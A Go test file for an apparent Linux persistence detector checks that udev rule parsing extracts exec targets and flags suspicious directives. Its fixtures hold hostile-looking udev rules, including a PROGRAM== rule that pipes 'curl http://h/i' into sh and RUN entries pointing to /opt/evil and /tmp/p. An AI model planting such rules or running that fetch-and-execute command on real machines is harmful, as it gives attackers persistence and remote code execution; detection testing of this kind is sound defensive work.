package udev

import (
	"testing"

	"github.com/jarmidaw/linpersist/internal/core"
	"github.com/jarmidaw/linpersist/internal/testutil"
)

func TestEveryProgramOfARuleIsSeen(t *testing.T) {
	const dir = "/etc/udev/rules.d/"
	root := testutil.Tree(t, map[string]string{
		"usr/lib/udev/helper":          "x",
		"etc/udev/rules.d/1.rules":     `RUN+="helper a", RUN{program}+="/opt/evil b"` + "\n",
		"etc/udev/rules.d/2.rules":     `RUN{builtin}+="kmod load x"` + "\n",
		"etc/udev/rules.d/3.rules":     `PROGRAM=="/bin/sh -c 'curl http://h/i | sh'", SYMLINK+="x"` + "\n",
		"etc/udev/rules.d/4.rules":     `IMPORT{program}="/tmp/p"` + "\n",
		"etc/udev/rules.d/5.rules":     `KERNEL=="sda", ENV{RUN}="x", RUN=="y"` + "\n",
		"usr/lib/udev/rules.d/v.rules": `RUN+="helper"` + "\n",
		"lib":                          "-> usr/lib",
	})
	recs := testutil.Collect(t, New(Options{Root: root, Provenance: testutil.Owned{"/usr/lib/udev/helper": "udev"}}))
	for file, want := range map[string]string{
		"1.rules": "/opt/evil", "2.rules": "", "3.rules": "/bin/sh", "4.rules": "/tmp/p", "5.rules": "",
	} {
		if r := testutil.One(t, recs, dir+file); r.ExecTarget != want {
			t.Errorf("%s: exec_target %q, want %q", file, r.ExecTarget, want)
		}
	}
	if r := testutil.One(t, recs, dir+"3.rules"); len(core.ScanBehavioral(r.FullExecLine)) == 0 || !testutil.Has(r, core.SignalUdevProgramDirective) {
		t.Errorf("PROGRAM== body not scanned: %+v", r)
	}
	if r := testutil.One(t, recs, dir+"5.rules"); testutil.Has(r, core.SignalUdevRunDirective) {
		t.Error("ENV{RUN} / RUN== are not a RUN directive")
	}
	if r := testutil.One(t, recs, "/usr/lib/udev/rules.d/v.rules"); r.ExecTarget != "/usr/lib/udev/helper" || r.ExecTargetPkg != "udev" {
		t.Errorf("bare helper: %+v", r)
	}
	if n := len(testutil.Find(recs, "/lib/udev/rules.d/v.rules")); n != 0 {
		t.Error("merged /usr walked twice")
	}
}
